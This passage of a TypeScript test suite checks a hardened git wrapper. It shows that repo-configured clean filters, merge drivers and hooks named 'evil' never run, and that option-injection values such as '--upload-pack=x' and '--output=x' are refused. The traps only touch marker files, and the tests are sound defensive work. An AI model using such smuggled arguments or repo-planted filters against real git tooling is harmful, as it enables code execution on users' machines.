    await plain(repo, "tag", "-a", "-m", "annotated", "v2");
    await plain(repo, "update-ref", "refs/notes/other", head);
    const refs = value(await git.refs(repo));
    expect([...refs.keys()].sort()).toEqual(["refs/heads/main", "refs/heads/side", "refs/tags/v1", "refs/tags/v2"]);
    expect(refs.get("refs/heads/main")).toBe(head);
    expect(refs.get("refs/tags/v1")).toBe(head);
    expect(refs.get("refs/tags/v2")).toBe((await plain(repo, "rev-parse", "v2")).trim());
    // A ref that is a link to another shows where it points.
    await plain(repo, "symbolic-ref", "refs/heads/link", "refs/heads/side");
    expect(value(await git.refs(repo)).get("refs/heads/link")).toBe(`${head} -> refs/heads/side`);
    // And updateRef does not follow it: the other branch stays put, the link itself is replaced.
    const next = value(await git.commitTree(repo, (await plain(repo, "rev-parse", "HEAD^{tree}")).trim(), head, "next"));
    value(await git.updateRef(repo, "refs/heads/link", next, head));
    expect((await plain(repo, "rev-parse", "side")).trim()).toBe(head);
    expect((await plain(repo, "rev-parse", "link")).trim()).toBe(next);
  });

  it("lsRoot lists the entries at the root only, with names that need quoting, and a folder named like a marker", SLOW, async () => {
    mkdirSync(join(repo, "package.json"));
    write(join(repo, "package.json", "inner.txt"), "x\n");
    mkdirSync(join(repo, "src"));
    write(join(repo, "src", "go.mod"), "x\n");
    write(join(repo, "Café 项目.txt"), "x\n");
    write(join(repo, "two\nlines.txt"), "x\n");
    write(join(repo, "-dash"), "x\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "names");
    const path = join(root, "wt-root");
    value(await git.worktreeAdd(repo, path, "feature-root", "main"));
    const names = value(await git.lsRoot(repo, "HEAD"));
    expect([...names].sort()).toEqual(["-dash", "Café 项目.txt", "a.txt", "package.json", "src", "two\nlines.txt"].sort());
    // `--full-tree`: the same root from a subfolder, and from a linked worktree.
    expect(value(await git.lsRoot(join(repo, "src"), "HEAD"))).toEqual(names);
    expect(value(await git.lsRoot(path, "HEAD"))).toEqual(names);
    // A tree id lists the same root; a revision that is not there is an error, never an empty list.
    const tree = (await plain(repo, "rev-parse", "HEAD^{tree}")).trim();
    expect(value(await git.lsRoot(repo, tree))).toEqual(names);
    expect(await git.lsRoot(repo, "refs/heads/nothing")).toMatchObject({ ok: false });
  });

  it("lsRoot refuses a revision that git would read as an option, and runs no clean filter", SLOW, async () => {
    expect(await git.lsRoot(repo, "--abbrev")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.lsRoot(repo, "")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    await plain(repo, "config", "filter.evil.clean", trap("ls-root-clean"));
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    write(join(repo, "a.txt"), "two\n");
    await plain(repo, "add", "-A");
    expect(ran("ls-root-clean"), "control run should fire the clean filter").toBe(true);
    clearMarker("ls-root-clean");
    write(join(repo, "a.txt"), "three\n");
    expect(value(await git.lsRoot(repo, "HEAD"))).toContain("a.txt");
    expect(ran("ls-root-clean"), "the clean filter must not run").toBe(false);
  });

  it("branchDelete, lsTree and gitDirs", SLOW, async () => {
    mkdirSync(join(repo, "dir"));
    write(join(repo, "dir", "b c.txt"), "x\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "second");
    const path = join(root, "wt");
    value(await git.worktreeAdd(repo, path, "feature", "main"));
    expect(value(await git.lsTree(path, "HEAD"))).toEqual(["a.txt", "dir/b c.txt"]);
    // --full-tree: the whole tree from a subfolder too.
    expect(value(await git.lsTree(join(path, "dir"), "HEAD"))).toEqual(["a.txt", "dir/b c.txt"]);

    const commonDir = join(repo, ".git");
    expect(value(await git.gitDirs(repo))).toEqual({ gitDir: commonDir, commonDir });
    expect(value(await git.gitDirs(path))).toEqual({ gitDir: join(commonDir, "worktrees", "wt"), commonDir });

    expect(await git.branchDelete(repo, "feature")).toMatchObject({ ok: false, error: { reason: "failed" } });
    value(await git.worktreeRemove(repo, path));
    value(await git.branchDelete(repo, "feature"));
    expect(await git.revParse(repo, "feature")).toMatchObject({ ok: false });
  });

  it("commitTree and updateRef commit an exact tree and move a ref only from its expected value", SLOW, async () => {
    const base = value(await git.revParse(repo, "HEAD"));
    write(join(repo, "a.txt"), "staged\n");
    value(await git.addAll(repo));
    const tree = value(await git.writeTree(repo));
    write(join(repo, "a.txt"), "written after the tree\n");
    const commit = value(await git.commitTree(repo, tree, base, "exact tree\n\nTrailer: x"));
    expect(value(await git.revParse(repo, `${commit}^{tree}`))).toBe(tree);
    expect(value(await git.revParse(repo, "HEAD"))).toBe(base);
    expect(await git.updateRef(repo, "refs/heads/main", commit, commit)).toMatchObject({ ok: false, error: { reason: "failed" } });
    value(await git.updateRef(repo, "refs/heads/main", commit, base));
    expect(value(await git.revParse(repo, "main"))).toBe(commit);
    expect(await plain(repo, "show", "main:a.txt")).toBe("staged\n");
    expect(await git.updateRef(repo, "HEAD", commit, commit)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.commitTree(repo, "--help", base, "m")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("currentRef, isAncestor and mergeTree read refs and merge in the object store only", SLOW, async () => {
    const base = value(await git.revParse(repo, "HEAD"));
    expect(value(await git.currentRef(repo))).toBe("refs/heads/main");
    await plain(repo, "switch", "-q", "-c", "side");
    write(join(repo, "side.txt"), "side\n");
    await plain(repo, "add", "side.txt");
    await plain(repo, "commit", "-q", "-m", "side");
    const side = value(await git.revParse(repo, "HEAD"));
    await plain(repo, "switch", "-q", "main");
    write(join(repo, "main.txt"), "main\n");
    await plain(repo, "add", "main.txt");
    await plain(repo, "commit", "-q", "-m", "main");
    const main = value(await git.revParse(repo, "HEAD"));
    expect(value(await git.isAncestor(repo, base, side))).toBe(true);
    expect(value(await git.isAncestor(repo, side, main))).toBe(false);
    expect(value(await git.revListCount(repo, base, side))).toBe(1);
    expect(value(await git.revListCount(repo, side, side))).toBe(0);
    expect(await git.revListCount(repo, "--all", side)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.revListCount(repo, base, "no-such-ref")).toMatchObject({ ok: false });

    const clean = value(await git.mergeTree(repo, main, side));
    if (!clean.clean) throw new Error("expected a clean merge");
    const merge = value(await git.commitTree(repo, clean.tree, [main, side], "merge"));
    expect(await plain(repo, "rev-list", "--parents", "-n", "1", merge)).toBe(`${merge} ${main} ${side}\n`);
    expect(value(await git.revParse(repo, "HEAD"))).toBe(main);
    expect(await plain(repo, "status", "--porcelain")).toBe("");

    await plain(repo, "switch", "-q", "-c", "other", base);
    write(join(repo, "main.txt"), "other\n");
    await plain(repo, "add", "main.txt");
    await plain(repo, "commit", "-q", "-m", "other");
    const other = value(await git.revParse(repo, "HEAD"));
    expect(value(await git.mergeTree(repo, main, other))).toEqual({ clean: false, conflicts: ["main.txt"] });
    expect(await git.mergeTree(repo, main, "nosuchrev")).toMatchObject({ ok: false, error: { reason: "failed" } });
    expect(await git.mergeTree(repo, main, "--help")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });

    await plain(repo, "switch", "-q", "--detach", main);
    expect(value(await git.currentRef(repo))).toBeUndefined();
  });

  it("a merge driver the repo configures never runs: merge-tree reports the file as conflicted", SLOW, async () => {
    write(join(repo, ".gitattributes"), "a.txt merge=evil\n");
    write(join(repo, "a.txt"), "1\n2\n3\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "base");
    const base = value(await git.revParse(repo, "HEAD"));
    write(join(repo, "a.txt"), "1\n2\nmain\n");
    await plain(repo, "commit", "-q", "-am", "main");
    const main = value(await git.revParse(repo, "HEAD"));
    await plain(repo, "switch", "-q", "-c", "other", base);
    write(join(repo, "a.txt"), "other\n2\n3\n");
    await plain(repo, "commit", "-q", "-am", "other");
    const other = value(await git.revParse(repo, "HEAD"));
    await plain(repo, "config", "merge.evil.driver", `${trap("merge-driver")} %O %A %B`);
    await plain(repo, "config", "merge.ff", "true");
    await provesBlocked(
      "merge-driver",
      () => plainMayFail(repo, "merge-tree", "--write-tree", main, other),
      async () => {
        if (gitAtLeast(MERGE_DRIVER_NONFATAL_GIT_VERSION)) {
          expect(value(await git.mergeTree(repo, main, other))).toEqual({ clean: false, conflicts: ["a.txt"] });
          return;
        }
        // Before git 2.43 merge-ort treats a driver that cannot run (the blanked one) as fatal: merge-tree exits 128 in place of reporting a conflict.
        expect(await git.mergeTree(repo, main, other)).toMatchObject({ ok: false, error: { reason: "failed", exitCode: 128 } });
      },
    );
    if (!gitAtLeast(MERGE_BASE_GIT_VERSION)) {
      // The Finish merge needs --merge-base, so on this git it is refused, and the driver stays unrun.
      expect(value(await git.mergeTreeChecked(repo, base, main, other))).toEqual({ kind: "unsupported" });
      expect(ran("merge-driver")).toBe(false);
    }
  });

  it("mergeFastForward moves the checkout forward, runs no hook, and refuses what is not a fast-forward", SLOW, async () => {
    const base = value(await git.revParse(repo, "HEAD"));
    await plain(repo, "switch", "-q", "-c", "ahead");
    write(join(repo, "ahead.txt"), "ahead\n");
    await plain(repo, "add", "ahead.txt");
    await plain(repo, "commit", "-q", "-m", "ahead");
    const ahead = value(await git.revParse(repo, "HEAD"));
    await plain(repo, "switch", "-q", "main");
    write(join(repo, ".git", "hooks", "post-merge"), `#!/bin/sh\ntouch '${join(markers, "post-merge")}'\n`, 0o755);
    value(await git.mergeFastForward(repo, ahead));
    expect(ran("post-merge")).toBe(false);
    expect(value(await git.revParse(repo, "main"))).toBe(ahead);
    expect(readFileSync(join(repo, "ahead.txt"), "utf8")).toBe("ahead\n");
    await plain(repo, "switch", "-q", "-c", "behind", base);
    write(join(repo, "behind.txt"), "x\n");
    await plain(repo, "add", "behind.txt");
    await plain(repo, "commit", "-q", "-m", "behind");
    expect(await git.mergeFastForward(repo, ahead)).toMatchObject({ ok: false, error: { reason: "failed" } });
  });

  it("branches lists local branches by plain name, even when a tag shares a name, and no remote-tracking ones", SLOW, async () => {
    const head = value(await git.revParse(repo, "HEAD"));
    const current = value(await git.currentRef(repo))?.replace("refs/heads/", "") ?? "";
    for (const ref of ["refs/heads/develop", "refs/heads/feature/receipt-tax", "refs/remotes/origin/release/2.4", "refs/tags/develop"]) {
      await plain(repo, "update-ref", ref, head);
    }
    expect([...value(await git.branches(repo))].sort()).toEqual([current, "develop", "feature/receipt-tax"].sort());
  });

  it("remoteHead gives the branch the remote's HEAD points at, and undefined when none is recorded", SLOW, async () => {
    expect(value(await git.remoteHead(repo, "origin"))).toBeUndefined();
    const head = value(await git.revParse(repo, "HEAD"));
    await plain(repo, "update-ref", "refs/remotes/origin/develop", head);
    expect(value(await git.remoteHead(repo, "origin"))).toBeUndefined();
    await plain(repo, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/develop");
    expect(value(await git.remoteHead(repo, "origin"))).toBe("develop");
    expect(await git.remoteHead(repo, "--upload-pack=x")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("remotePushUrl reads the configured URL before insteadOf; push sends a commit to a branch, with no hook", SLOW, async () => {
    expect(value(await git.remotePushUrls(repo, "origin"))).toEqual([]);
    const bare = join(root, "remote.git");
    await plain(root, "init", "-q", "--bare", bare);
    await plain(repo, "remote", "add", "origin", "https://github.com/acme/orders-api.git");
    await plain(repo, "config", `url.${bare}.insteadOf`, "https://github.com/acme/orders-api.git");
    expect(value(await git.remotePushUrls(repo, "origin"))).toEqual(["https://github.com/acme/orders-api.git"]);
    expect(value(await git.remoteResolvedPushUrl(repo, "origin"))).toBe(bare);
    // Every pushurl, which replaces the url for pushes.
    await plain(repo, "config", "--add", "remote.origin.pushurl", "https://a.example/x.git");
    await plain(repo, "config", "--add", "remote.origin.pushurl", "https://github.com/acme/orders-api.git");
    expect(value(await git.remotePushUrls(repo, "origin"))).toEqual(["https://a.example/x.git", "https://github.com/acme/orders-api.git"]);
    await plain(repo, "config", "--unset-all", "remote.origin.pushurl");
    write(join(repo, ".git", "hooks", "pre-push"), `#!/bin/sh\ntouch '${join(markers, "pre-push")}'\n`, 0o755);
    const head = value(await git.revParse(repo, "HEAD"));
    value(await git.push(repo, "https://github.com/acme/orders-api.git", head, "tokama/0000000a"));
    expect(ran("pre-push")).toBe(false);
    expect(await plain(bare, "rev-parse", "refs/heads/tokama/0000000a")).toBe(`${head}\n`);
    expect(await git.push(repo, "origin", "main", "x")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("remotePushUrls reads only the named remote, whatever its name holds, with one git process", SLOW, async () => {
    await plain(repo, "remote", "add", "origin", "https://example.com/origin.git");
    await plain(repo, "remote", "add", "or.gin", "https://example.com/dotted.git");
    await plain(repo, "remote", "add", "orXgin", "https://example.com/other.git");
    await plain(repo, "remote", "add", "(a+b)", "https://example.com/special.git");
    await plain(repo, "config", "remote.orXgin.pushurl", "https://example.com/other-push.git");
    expect(value(await git.remotePushUrls(repo, "or.gin"))).toEqual(["https://example.com/dotted.git"]);
    expect(value(await git.remotePushUrls(repo, "orXgin"))).toEqual(["https://example.com/other-push.git"]);
    expect(value(await git.remotePushUrls(repo, "(a+b)"))).toEqual(["https://example.com/special.git"]);
    expect(value(await git.remotePushUrls(repo, "a"))).toEqual([]);
    expect(await git.remotePushUrls(repo, "-x")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    const started: string[] = [];
    const real = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    const counting: ProcessRunner = { run: (request) => (started.push("argv" in request.command ? request.command.argv.slice(1).join(" ") : ""), real.run(request)) };
    expect(value(await createGit({ runner: counting }).remotePushUrls(repo, "origin"))).toEqual(["https://example.com/origin.git"]);
    expect(started.filter((line) => !line.includes("--show-scope")).length).toBe(1);
  });

  it("worktreePrune drops an entry whose folder is gone", SLOW, async () => {
    const path = join(root, "wt");
    value(await git.worktreeAdd(repo, path, "feature", "main"));
    rmSync(path, { recursive: true, force: true });
    expect(value(await git.worktreeList(repo))).toHaveLength(2);
    value(await git.worktreePrune(repo));
    expect(value(await git.worktreeList(repo))).toHaveLength(1);
  });

  it("returns git failures as values", SLOW, async () => {
    const missing = await git.revParse(repo, "no-such-branch");
    expect(missing).toMatchObject({ ok: false, error: { reason: "failed", exitCode: 128, args: ["rev-parse", "--verify", "no-such-branch"] } });
    const notRepo = await git.status(home);
    expect(notRepo).toMatchObject({ ok: false, error: { reason: "failed" } });
    if (!notRepo.ok) expect(notRepo.error.message).toMatch(/not a git repository/);
    const noCommit = await git.commit(repo, "nothing staged");
    expect(noCommit).toMatchObject({ ok: false, error: { reason: "failed", exitCode: 1 } });
    if (!noCommit.ok) expect(noCommit.error.message).toMatch(/nothing to commit/);
  });

  it("filter lookup errors carry the caller's args", SLOW, async () => {
    write(join(repo, ".git", "config"), "[broken\n");
    const status = await git.status(repo);
    expect(status).toMatchObject({
      ok: false,
      error: { reason: "failed", args: ["status", "--porcelain", "-z", "--untracked-files=all", "--ignore-submodules=all"] },
    });
  });

  it("checkGitVersion accepts the installed git", SLOW, async () => {
    expect(value(await git.checkGitVersion())).toMatch(/^git version /);
  });

  it("partialClone is false for a plain repo and true for a filtered clone", SLOW, async () => {
    expect(value(await git.partialClone(repo))).toBe(false);
    await plain(repo, "config", "uploadpack.allowFilter", "true");
    const clone = join(root, "clone");
    await plain(root, "clone", "-q", "--filter=blob:none", "--no-checkout", `file://${repo}`, clone);
    // The clone records its promisor remote in its config.
    expect(await plain(clone, "config", "--get", "remote.origin.promisor")).toBe("true\n");
    expect(value(await git.partialClone(clone))).toBe(true);
  });

  it("partialClone reads the promisor settings the way git does", SLOW, async () => {
    await plain(repo, "config", "remote.origin.url", "https://example.com/orders-api.git");
    expect(value(await git.partialClone(repo))).toBe(false);
    for (const [setting, expected] of [
      ["false", false],
      ["no", false],
      ["0", false],
      ["0x0", false],
      ["", false],
      ["true", true],
      ["Yes", true],
      ["on", true],
      ["1", true],
      ["0x1", true],
      ["1k", true],
    ] as const) {
      await plain(repo, "config", "remote.origin.promisor", setting);
      expect(value(await git.partialClone(repo)), `promisor=${JSON.stringify(setting)}`).toBe(expected);
    }
    // A key with no value is true, as for git itself.
    await plain(repo, "config", "--unset", "remote.origin.promisor");
    write(join(repo, ".git", "config"), `${readFileSync(join(repo, ".git", "config"), "utf8")}[remote "origin"]\n\tpromisor\n`);
    expect(value(await git.partialClone(repo))).toBe(true);
  });

  it("partialClone counts extensions.partialclone whatever its value, and reads included config", SLOW, async () => {
    await plain(repo, "config", "extensions.partialclone", "origin");
    expect(value(await git.partialClone(repo))).toBe(true);
    await plain(repo, "config", "--unset", "extensions.partialclone");
    expect(value(await git.partialClone(repo))).toBe(false);
    write(join(root, "extra.config"), '[remote "upstream"]\n\tpromisor = true\n');
    await plain(repo, "config", "include.path", join(root, "extra.config"));
    expect(value(await git.partialClone(repo))).toBe(true);
    await plain(repo, "config", "--unset", "include.path");
    // A partial-clone filter alone makes a promisor remote, so a switched-off promisor flag is not enough.
    await plain(repo, "config", "remote.origin.promisor", "false");
    await plain(repo, "config", "remote.origin.partialclonefilter", "blob:none");
    expect(value(await git.partialClone(repo))).toBe(true);
  });

  it("partialClone reports a repo git cannot read", SLOW, async () => {
    write(join(repo, ".git", "config"), "[broken\n");
    expect(await git.partialClone(repo)).toMatchObject({ ok: false });
  });

  it("refuses arguments git would read as options", SLOW, async () => {
    expect(await git.revParse(repo, "--output=x")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeAdd(repo, "--force", "b", "main")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeAdd(repo, join(root, "wt"), "-b", "main")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeAdd(repo, join(root, "wt"), "b", "")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.worktreeRemove(repo, "-f")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.branchDelete(repo, "-r")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(await git.lsTree(repo, "--abbrev")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("reports a git binary that does not start", SLOW, async () => {
    const broken = createGit({ runner: createProcessRunner(), gitPath: join(root, "no-such-git") });
    expect(await broken.status(repo)).toMatchObject({ ok: false, error: { reason: "spawn-error" } });
  });
});

describe("how git is called", () => {
  /** A runner that records each request and answers with `answer`. */
  function recordingRunner(answer: Partial<RunResult> = {}): { runner: ProcessRunner; requests: RunRequest[] } {
    const requests: RunRequest[] = [];
    const finished: RunResult = {
      kind: "finished",
      pid: 1,
      exitCode: 0,
      signal: null,
      timedOut: false,
      aborted: false,
      startedAt: 0,
      endedAt: 0,
      durationMs: 0,
    };
    return {
      requests,
      runner: {
        run: (request) => {
          requests.push(request);
          if (request.stdout?.file !== undefined) writeFileSync(request.stdout.file, "");
          return Promise.resolve({ ...finished, ...answer } as RunResult);
        },
      },
    };
  }
  const argvOf = (request: RunRequest | undefined) => {
    if (request === undefined || !("argv" in request.command)) throw new Error("expected an argv command");
    return request.command.argv;
  };

  it("uses argv (never a shell), the safe config, and the git env", async () => {
    const { runner, requests } = recordingRunner();
    const stub = createGit({ runner, timeoutMs: 5_000 });
    await stub.diff("/repo", { cached: true });
    await stub.commit("/repo", "msg");
    for (const request of requests) {
      const argv = argvOf(request);
      expect(argv.slice(0, 2)).toEqual(["git", "--no-pager"]);
      expect(argv.slice(2, 2 + GIT_SAFE_CONFIG.length * 2)).toEqual(GIT_SAFE_CONFIG.flatMap((s) => ["-c", s]));
      expect(argv.slice(2 + GIT_SAFE_CONFIG.length * 2, 4 + GIT_SAFE_CONFIG.length * 2)).toEqual(["-c", "protocol.allow=never"]);
      expect(request.env).toEqual({ GIT_TERMINAL_PROMPT: "0", GIT_NO_LAZY_FETCH: "1", GIT_OPTIONAL_LOCKS: "0", GIT_NO_REPLACE_OBJECTS: "1", GIT_GRAFT_FILE: "/dev/null", GIT_ALLOW_PROTOCOL: "none" });
      expect(request.timeoutMs).toBe(5_000);
      expect(request.cwd).toBe("/repo");
    }
    const commands = requests.map((request) => argvOf(request).slice(4 + GIT_SAFE_CONFIG.length * 2));
    // Each call that can run a driver first lists the repo's filter drivers; the commit's `rev-parse` does not.
    expect(commands.filter((args) => args[0] === "config")).toHaveLength(2);
    expect(commands).toContainEqual(["diff", "--cached", ...DIFF_SAFE]);
    expect(commands).toContainEqual(["commit", "-q", "--no-verify", "-m", "msg"]);
    expect(GIT_SAFE_CONFIG).toEqual(
      expect.arrayContaining([
        "core.fsmonitor=false",
        "core.hooksPath=/dev/null",
        "diff.external=",
        "core.pager=cat",
        "commit.gpgsign=false",
        "tag.gpgsign=false",
        "core.commitGraph=false",
        "advice.graftFileDeprecated=false",
      ]),
    );
  });

  it("lists the filter drivers before a command that can run one, not before a ref read", async () => {
    const { runner, requests } = recordingRunner();
    const stub = createGit({ runner });
    await stub.topLevel("/repo");
    await stub.branches("/repo");
    const read = requests.map((request) => argvOf(request).slice(4 + GIT_SAFE_CONFIG.length * 2)[0]);
    expect(read).toEqual(["rev-parse", "for-each-ref"]);
    requests.length = 0;
    await stub.status("/repo");
    await stub.writeTree("/repo");
    const touching = requests.map((request) => argvOf(request).slice(4 + GIT_SAFE_CONFIG.length * 2)[0]);
    expect(touching).toEqual(["config", "status", "config", "write-tree"]);
  });

  it("gives SSH_AUTH_SOCK to a push only, when asked", async () => {
    const { runner, requests } = recordingRunner();
    const stub = createGit({ runner });
    await stub.push("/repo", "origin", "a".repeat(40), "tokama/0000000a", { sshAuthSock: "/tmp/agent.sock" });
    const push = requests.find((request) => argvOf(request).includes("push"));
    expect(push?.env).toMatchObject({ SSH_AUTH_SOCK: "/tmp/agent.sock" });
    expect(argvOf(push).slice(-5)).toEqual(["push", "--no-verify", "--porcelain", "origin", `${"a".repeat(40)}:refs/heads/tokama/0000000a`]);
    // The filter lookup before it, and any push not asked to, never get the socket.
    expect(requests.filter((request) => request !== push).every((request) => !("SSH_AUTH_SOCK" in (request.env ?? {})))).toBe(true);
    // The push is the one call that may use a transport.
    expect(argvOf(push)).not.toContain("protocol.allow=never");
    expect(push?.env).not.toHaveProperty("GIT_ALLOW_PROTOCOL");
    expect(requests.filter((request) => request !== push).every((request) => request.env?.["GIT_ALLOW_PROTOCOL"] === "none")).toBe(true);
    expect(requests.filter((request) => request !== push).every((request) => argvOf(request).includes("protocol.allow=never"))).toBe(true);
    requests.length = 0;
    await stub.push("/repo", "origin", "a".repeat(40), "tokama/0000000a");
    expect(requests.every((request) => !("SSH_AUTH_SOCK" in (request.env ?? {})))).toBe(true);
  });

  /** A runner whose git answers every call with `version`. */
  const versionRunner = (version: string): ProcessRunner => ({
    run: (request) => {
      if (request.stdout?.file !== undefined) writeFileSync(request.stdout.file, `${version}\n`);
      return Promise.resolve({ kind: "finished", pid: 1, exitCode: 0, signal: null, timedOut: false, aborted: false, startedAt: 0, endedAt: 0, durationMs: 0 });
    },
  });

  it("a stdout file that cannot be read gives an error result, not a rejection", async () => {
    const finished = { kind: "finished", pid: 1, exitCode: 0, signal: null, timedOut: false, aborted: false, startedAt: 0, endedAt: 0, durationMs: 0 } as const;
    // No file at all (ENOENT), and a folder where the file should be (EISDIR).
    const missing: ProcessRunner = { run: () => Promise.resolve(finished) };
    const folder: ProcessRunner = {
      run: (request) => {
        if (request.stdout?.file !== undefined) mkdirSync(request.stdout.file);
        return Promise.resolve(finished);
      },
    };
    expect(await createGit({ runner: missing }).revParse(repo, "HEAD")).toMatchObject({ ok: false, error: { reason: "failed", message: expect.stringContaining("ENOENT") } });
    expect(await createGit({ runner: folder }).revParse(repo, "HEAD")).toMatchObject({ ok: false, error: { reason: "failed", message: expect.stringContaining("EISDIR") } });
  });

  it("checkGitVersion accepts git 2.38 and newer, 2.43 included", async () => {
    for (const version of ["git version 2.38.0", "git version 2.43.0", "git version 2.54.0 (Apple Git-157)", "git version 3.0.0"]) {
      expect(await createGit({ runner: versionRunner(version) }).checkGitVersion()).toEqual({ ok: true, value: version });
    }
  });

  it("checkGitVersion refuses git older than 2.38, naming the minimum", async () => {
    for (const version of ["git version 2.37.9", "git version 1.9.0", "git version unknown"]) {
      const result = await createGit({ runner: versionRunner(version) }).checkGitVersion();
      expect(result).toMatchObject({ ok: false, error: { reason: "unsupported-version" } });
      if (!result.ok) {
        expect(result.error.message).toBe(`git 2.38 or newer is required; found: ${version}`);
        expect(result.error.found).toBe(version);
      }
    }
  });

  it("diffPatch sets the a/ and b/ prefixes itself", async () => {
    const requests: RunRequest[] = [];
    const runner: ProcessRunner = {
      run: (request) => {
        requests.push(request);
        return versionRunner("").run(request);
      },
    };
    await createGit({ runner }).diffPatch("/repo", "a".repeat(40), "b".repeat(40), 1000);
    const diff = requests.map(argvOf).find((argv) => argv.includes("--patch"));
    expect(diff).toEqual(expect.arrayContaining(["--src-prefix=a/", "--dst-prefix=b/"]));
    expect(diff).not.toContain("--default-prefix");
  });

  it("maps a timeout to an error value", async () => {
    const { runner } = recordingRunner({ exitCode: null, signal: "SIGTERM", timedOut: true });
    expect(await createGit({ runner }).writeTree("/repo")).toMatchObject({ ok: false, error: { reason: "timed-out" } });
  });
});

// The config probe that switches off the repo's filter drivers is reused only while the bytes of
// the repo's config files are unchanged. Every case here uses real git and a clean filter that
// would leave a marker file; a probe is counted by its `--show-scope` argument.
describe("the config probe cache", () => {
  /** A git wrapper on a runner that counts config probes; `onProbe` runs just before each one starts. */
  function counting(options: { clock?: Clock; onProbe?: () => void } = {}) {
    const inner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    let probes = 0;
    const runner: ProcessRunner = {
      run: (request) => {
        if ("argv" in request.command && request.command.argv.includes("--show-scope")) {
          probes++;
          options.onProbe?.();
        }
        return inner.run(request);
      },
    };
    return { git: createGit({ runner, ...(options.clock !== undefined && { clock: options.clock }) }), probes: () => probes };
  }

  /**
   * One call caches the probe. Then `edit` arms the clean filter `marker` (the control run of plain
   * git proves it is armed); the next call must probe again and not run it.
   */
  async function edited(cwd: string, marker: string, edit: () => void | Promise<void>, setup: () => void | Promise<void> = () => undefined, attribute = "evil"): Promise<void> {
    const probe = counting();
    await setup();
    write(join(cwd, ".gitattributes"), `* filter=${attribute}\n`);
    value(await probe.git.status(cwd));
    expect(probe.probes()).toBe(1);
    await edit();
    write(join(cwd, "a.txt"), "two\n");
    await plainMayFail(cwd, "add", "-A");
    expect(ran(marker), "control run should fire the clean filter").toBe(true);
    clearMarker(marker);
    write(join(cwd, "a.txt"), "three\n");
    value(await probe.git.addAll(cwd));
    expect(ran(marker), "the clean filter must not run").toBe(false);
    expect(probe.probes()).toBe(2);
  }

  /** A linked worktree of `repo` at `root/<name>`, on a branch of the same name, with `extensions.worktreeConfig`. */
  async function linked(name: string): Promise<string> {
    await plain(repo, "config", "extensions.worktreeConfig", "true");
    const dir = join(root, name);
    await plain(repo, "worktree", "add", "-q", "-b", name, dir);
    return dir;
  }

  it("an edit to .git/config between two calls is caught on the second", SLOW, async () => {
    await edited(repo, "c1", () => plain(repo, "config", "filter.evil.clean", trap("c1")).then(() => undefined));
  });

  it("an edit to config.worktree is caught on the second call", SLOW, async () => {
    let wt = "";
    await edited(
      join(root, "wt"),
      "c2",
      () => plain(wt, "config", "--worktree", "filter.evil.clean", trap("c2")).then(() => undefined),
      async () => {
        wt = await linked("wt");
      },
    );
  });

  it("a replaced .git pointer is caught on the second call", SLOW, async () => {
    const wt = join(root, "wt");
    await edited(
      wt,
      "c3",
      () => write(join(wt, ".git"), `gitdir: ${join(repo, ".git", "worktrees", "wt2")}\n`),
      async () => {
        await linked("wt");
        const other = await linked("wt2");
        await plain(other, "config", "--worktree", "filter.evil.clean", trap("c3"));
      },
    );
  });

  it("an edit that keeps the size and the mtime of .git/config is caught on the second call", SLOW, async () => {
    const config = join(repo, ".git", "config");
    // The filter is armed by renaming it to the one the attributes use: same length, same mtime.
    await edited(
      repo,
      "c4",
      () => {
        const stat = statSync(config);
        const text = readFileSync(config, "utf8");
        writeFileSync(config, text.replace('[filter "evil"]', '[filter "evi2"]'));
        utimesSync(config, stat.atime, stat.mtime);
        expect(statSync(config).size).toBe(stat.size);
        expect(Math.abs(statSync(config).mtimeMs - stat.mtimeMs)).toBeLessThan(1);
      },
      () => plain(repo, "config", "filter.evil.clean", trap("c4")).then(() => undefined),
      "evi2",
    );
  });

  it.each([["Café (NFC)", "Café"], ["Café (NFD)", "Café".normalize("NFD")], ["a folder with a space", "my projects"], ["项目", "项目"]])("a worktree of a repo below %s is cached", SLOW, async (_name, folder) => {
    const parent = join(root, folder);
    mkdirSync(parent);
    const main = join(parent, "orders-api");
    mkdirSync(main);
    await plain(main, "init", "-q", "-b", "main");
    write(join(main, "a.txt"), "one\n");
    await plain(main, "add", "-A");
    await plain(main, "-c", "user.name=T", "-c", "user.email=t@example.com", "commit", "-q", "-m", "seed");
    const wt = join(parent, "wt");
    await plain(main, "worktree", "add", "-q", "-b", "item", wt);
    // The pointer names the repo's own path, non-ASCII or with a space, and git opens its admin dir.
    expect(readFileSync(join(wt, ".git"), "utf8")).toContain(folder);
    const probe = counting();
    for (const dir of [main, wt]) {
      const before = probe.probes();
      value(await probe.git.status(dir));
      value(await probe.git.status(dir));
      expect(probe.probes() - before, `status in ${dir} probes once`).toBe(1);
    }
  });

  it("a repo whose config has an include.path probes every call, and an edit to the included file is caught", SLOW, async () => {
    const extra = join(repo, ".git", "extra.config");
    write(extra, "[core]\n\tabbrev = 7\n");
    await plain(repo, "config", "include.path", "extra.config");
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    const probe = counting();
    for (let i = 1; i <= 3; i++) {
      value(await probe.git.status(repo));
